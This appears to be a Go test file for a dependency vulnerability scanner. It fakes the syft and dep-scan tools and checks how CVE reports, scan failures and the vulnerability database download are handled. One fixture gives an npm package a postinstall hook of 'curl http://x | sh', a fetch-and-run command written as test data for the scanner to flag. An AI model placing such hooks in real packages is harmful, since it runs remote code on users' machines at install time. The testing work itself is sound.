package scanner

import (
	"context"
	"errors"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/securestor/securestor/internal/vulndata"
)

const depScanReport = `{"bomFormat":"CycloneDX","components":[],"vulnerabilities":[
{"id":"CVE-2019-10744","description":"Prototype pollution","ratings":[{"severity":"medium","score":5},{"severity":"critical","score":"9.1"}],
 "source":{"url":"https://nvd.nist.gov/vuln/detail/CVE-2019-10744"},"advisories":[{"url":"https://example.org/a"},{"url":"https://example.org/a"}],
 "affects":[{"ref":"pkg:npm/lodash@4.17.4","versions":[{"version":"4.17.4","status":"affected"},{"version":"4.17.12","status":"unaffected"}]}]},
{"id":"MAL-2024-1","ratings":[],"affects":[{"ref":"pkg:npm/%40scope/bad@1.0.0"}]},
{"id":"CVE-2021-44228","ratings":[{"severity":"critical","score":10}],"affects":[{"ref":"pkg:maven/org.apache.logging.log4j/log4j-core@2.14.1?type=jar"}]},
{"id":"CVE-1","ratings":[],"affects":[]}]}`

// fakeDepScan installs stand-ins for syft and dep-scan. script is what
// "python3 -m depscan.cli" does; $BOM and $REPORT name its input and report.
func fakeDepScan(t *testing.T, script string) (dir string) {
	t.Helper()
	dir = t.TempDir()
	bin := filepath.Join(dir, "bin")
	writeProgram(t, filepath.Join(bin, "syft"), `echo '{"bomFormat":"CycloneDX","components":[{"name":"lodash","version":"4.17.4","purl":"pkg:npm/lodash@4.17.4"},{"name":"a file"}]}'`)
	writeProgram(t, filepath.Join(bin, "depscan"), "exit 0")
	writeProgram(t, filepath.Join(bin, "python3"), `BOM="$4"; REPORT="$6/$(basename "$4")"; env > '`+dir+`/env'; cp "$BOM" '`+dir+`/bom'`+"\n"+script)
	db := filepath.Join(dir, "db")
	if err := os.MkdirAll(db, 0o755); err != nil {
		t.Fatal(err)
	}
	for name, text := range map[string]string{depScanDBFile: "x", depScanDBMarker: "ghcr.io/app:v6\n"} {
		if err := os.WriteFile(filepath.Join(db, name), []byte(text), 0o600); err != nil {
			t.Fatal(err)
		}
	}
	t.Setenv("PATH", bin+":/usr/bin:/bin")
	t.Setenv("VDB_HOME", db)
	t.Setenv("DEPSCAN_DB", "")
	return dir
}

func reportScript(report string) string { return "cat > \"$REPORT\" <<'END'\n" + report + "\nEND" }

func testArtifact(t *testing.T) string {
	t.Helper()
	path := filepath.Join(t.TempDir(), "artifact")
	if err := os.WriteFile(path, []byte("content"), 0o600); err != nil {
		t.Fatal(err)
	}
	return path
}

func TestDepScanFindings(t *testing.T) {
	dir := fakeDepScan(t, reportScript(depScanReport))
	res, err := NewDepScanScanner().Scan(context.Background(), testArtifact(t), "pypi")
	if err != nil {
		t.Fatal(err)
	}
	if len(res.Vulnerabilities) != 4 || res.Summary.Critical != 3 {
		t.Fatalf("%+v", res)
	}
	v := res.Vulnerabilities[0]
	if v.CVE != "CVE-2019-10744" || v.Package != "lodash" || v.Version != "4.17.4" || v.FixedIn != "4.17.12" || v.CVSS != 9.1 ||
		v.Severity != "CRITICAL" || len(v.References) != 2 {
		t.Errorf("%+v", v)
	}
	if v := res.Vulnerabilities[1]; v.Package != "@scope/bad" || v.Severity != "CRITICAL" {
		t.Errorf("malicious package: %+v", v)
	}
	if v := res.Vulnerabilities[2]; v.Package != "log4j-core" || v.Version != "2.14.1" {
		t.Errorf("maven package: %+v", v)
	}
	if v := res.Vulnerabilities[3]; v.ID != "CVE-1" || v.Severity != "UNKNOWN" {
		t.Errorf("finding without a package: %+v", v)
	}
	// It must use the database as it is, or it downloads several GB
	env, _ := os.ReadFile(filepath.Join(dir, "env"))
	for _, want := range []string{"VDB_DATABASE_URL=ghcr.io/app:v6\n", "VDB_AGE_HOURS=876000\n", "VDB_HOME=" + dir + "/db\n"} {
		if !strings.Contains(string(env), want) {
			t.Errorf("no %q", want)
		}
	}
	// Two runs that create the same cache folder at once fail
	for _, line := range strings.Split(string(env), "\n") {
		if strings.HasPrefix(line, "HOME=") && line == "HOME="+os.Getenv("HOME") {
			t.Error("runs share the server's home folder")
		}
	}
	if bom, _ := os.ReadFile(filepath.Join(dir, "bom")); strings.Contains(string(bom), "a file") {
		t.Errorf("a component that is no package was looked up: %s", bom)
	}
}

func TestDepScanFailuresAreNotCleanResults(t *testing.T) {
	for name, script := range map[string]string{
		"it exits with 1":              "echo broken database >&2; exit 1",
		"it writes no report":          "echo skipped",
		"it fails after the message":   "echo 'No vulnerabilities found!'; exit 1",
		"the report is cut off":        reportScript(`{"bomFormat":"CycloneDX","vuln`),
		"the report lists no findings": reportScript(`{"bomFormat":"CycloneDX"}`),
	} {
		fakeDepScan(t, script)
		if res, err := NewDepScanScanner().Scan(context.Background(), testArtifact(t), "pypi"); err == nil {
			t.Errorf("%s: %+v", name, res)
		}
	}
	fakeDepScan(t, reportScript(`{"bomFormat":"CycloneDX","vulnerabilities":[]}`))
	if res, err := NewDepScanScanner().Scan(context.Background(), testArtifact(t), "pypi"); err != nil || len(res.Vulnerabilities) != 0 {
		t.Errorf("nothing found: %+v %v", res, err)
	}
	// What dep-scan 6.3.2 prints when no package matched; it writes no report then
	fakeDepScan(t, `printf '\033[2;36m[10:57:54]\033[0m\033[2;36m \033[0m\033[34mINFO    \033[0m No vulnerabilities found!\n'`)
	if res, err := NewDepScanScanner().Scan(context.Background(), testArtifact(t), "pypi"); err != nil || len(res.Vulnerabilities) != 0 || res.Metadata["packages"] != 1 {
		t.Errorf("nothing matched: %+v %v", res, err)
	}
	t.Setenv("VDB_HOME", t.TempDir())
	if _, err := NewDepScanScanner().Scan(context.Background(), testArtifact(t), "pypi"); err == nil || !strings.Contains(err.Error(), "has not been downloaded") {
		t.Errorf("no database: %v", err)
	}
}

func TestDepScanWithoutPackagesDoesNotRun(t *testing.T) {
	dir := fakeDepScan(t, "exit 1")
	writeProgram(t, filepath.Join(dir, "bin", "syft"), `echo '{"bomFormat":"CycloneDX"}'`)
	if res, err := NewDepScanScanner().Scan(context.Background(), testArtifact(t), "pypi"); err != nil || len(res.Vulnerabilities) != 0 {
		t.Errorf("%+v %v", res, err)
	}
}

func TestDepScanUsesAGivenSBOM(t *testing.T) {
	dir := fakeDepScan(t, reportScript(depScanReport))
	writeProgram(t, filepath.Join(dir, "bin", "syft"), "exit 1")
	sbom := filepath.Join(t.TempDir(), "bom.json")
	text := `{"bomFormat":"CycloneDX","components":[{"name":"log4j-core","version":"2.14.1","purl":"pkg:maven/org.apache.logging.log4j/log4j-core@2.14.1"}]}`
	if err := os.WriteFile(sbom, []byte(text), 0o600); err != nil {
		t.Fatal(err)
	}
	if res, err := NewDepScanScanner().Scan(context.Background(), sbom, "maven"); err != nil || len(res.Vulnerabilities) != 4 {
		t.Errorf("%+v %v", res, err)
	}
	if got, _ := os.ReadFile(filepath.Join(dir, "bom")); !strings.Contains(string(got), "log4j-core@2.14.1") || !strings.Contains(string(got), `"metadata":{`) {
		t.Errorf("input: %s", got)
	}
}

// The npm scanner keeps its own findings when dep-scan fails, and says that
// the result is incomplete.
func TestNPMScannerReportsDepScan(t *testing.T) {
	pkg := filepath.Join(t.TempDir(), "demo.tgz")
	if err := os.WriteFile(pkg, tgzBytes(t, map[string][]byte{
		"package/package.json": []byte(`{"name":"demo","version":"1.0.0","scripts":{"postinstall":"curl http://x | sh"}}`)}), 0o600); err != nil {
		t.Fatal(err)
	}
	scan := func() *ScanResult {
		t.Helper()
		res, err := NewNPMPackageScanner().Scan(context.Background(), pkg, "npm")
		if err != nil {
			t.Fatal(err)
		}
		return res
	}
	has := func(res *ScanResult, id string) bool {
		for _, v := range res.Vulnerabilities {
			if v.ID == id {
				return true
			}
		}
		return false
	}
	fakeDepScan(t, reportScript(depScanReport))
	if res := scan(); !has(res, "CVE-2019-10744") || res.Metadata[ScanErrorMetadataKey] != nil {
		t.Errorf("%+v", res)
	}
	fakeDepScan(t, "exit 1")
	if res := scan(); len(res.Vulnerabilities) == 0 || res.Metadata[ScanErrorMetadataKey] == nil {
		t.Errorf("a failure went unnoticed: %+v", res)
	}
	t.Setenv("DEPSCAN_DB", "off")
	if res := scan(); res.Metadata[ScanErrorMetadataKey] != nil {
		t.Errorf("turned off, yet reported as failed: %+v", res.Metadata)
	}
	if NewDepScanScanner().IsAvailable() {
		t.Error("dep-scan is available although it is turned off")
	}
}

// Scans wait for the first download, but not longer than they may run.
func TestDepScanDatabaseDownload(t *testing.T) {
	fakeDepScan(t, "")
	t.Setenv("VDB_HOME", "")
	root := t.TempDir()
	t.Setenv("DEPSCAN_DB_DIR", root)
	d := &depScanDBState{}
	if _, err := d.ensure(context.Background()); err == nil {
		t.Error("a database that does not exist was used")
	}
	d.begin()
	ctx, cancel := context.WithTimeout(context.Background(), 20*time.Millisecond)
	defer cancel()
	if _, err := d.ensure(ctx); err == nil || !strings.Contains(err.Error(), "downloading") {
		t.Errorf("while downloading: %v", err)
	}
	dir := filepath.Join(root, "20260101T000000.000")
	time.AfterFunc(20*time.Millisecond, func() {
		_ = os.MkdirAll(dir, 0o700)
		_ = os.WriteFile(filepath.Join(dir, vulndata.CompleteMark), nil, 0o600)
		d.finish(nil)
	})
	env, err := d.ensure(context.Background())
	if err != nil || !strings.Contains(strings.Join(env, "\n"), "VDB_HOME="+dir) {
		t.Errorf("after the download: %v %v", env, err)
	}
	d.begin()
	d.finish(errors.New("no network"))
	if _, err := d.ensure(context.Background()); err != nil {
		t.Errorf("a failed update made the installed database unusable: %v", err)
	}
	t.Setenv("DEPSCAN_DB_DIR", t.TempDir())
	if _, err := d.ensure(context.Background()); err == nil || !strings.Contains(err.Error(), "no network") {
		t.Errorf("failed first download: %v", err)
	}
}
